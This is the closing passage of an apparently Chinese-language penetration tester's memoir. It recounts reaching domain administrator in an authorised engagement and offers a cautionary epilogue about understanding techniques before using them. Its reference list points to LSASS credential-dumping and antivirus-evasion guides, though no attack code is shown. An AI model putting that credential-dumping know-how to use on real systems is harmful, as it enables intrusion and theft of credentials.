回到之前的分析，就像我一样，有经验的黑客需要分析工具盲区之外的点，这也许能通往真正的攻击路径，就如刚刚分析的一般，我找到了，成为了域管理员击穿了域，整个过程就花了不到48个小时，挽回了老师傅的面子，哈哈哈，我好歹苦练了这么多年，还是有些神通的。

### 后记

这是我本科毕业三年半第一次写这样的回忆录，时间真是一晃而过，我印象中，实际远不止三次，类似比赛中zerologon打脱域、在客户项目沟通模拟攻击锁死全局入站流量这种事情也发生了不少，~~当牛马就少不了和客户吹牛逼~~，好在和客户及时沟通，加上签署了渗透测试的授权书也就没啥大问题。总结下来，作为一个优秀的黑客，最好使用这些高级技术、奇技淫巧之前搞清楚底层机制，可能会发生什么后果，只是拿来就用可能会造成一些不可预料的后果。最后，师傅们新年愉快，happy hacking!

参考资料：

<https://xz.aliyun.com/news/17574>
<https://learn.microsoft.com/en-us/shows/defrag-tools/9-procdump>
<https://www.ired.team/offensive-security/credential-access-and-credential-dumping/dumping-lsass-passwords-without-mimikatz-minidumpwritedump-av-signature-bypass#minidumpwritedump--psscapturesnapshot>
《深入解析Windows操作系统-中文版》— 395页 — 进程反射机制
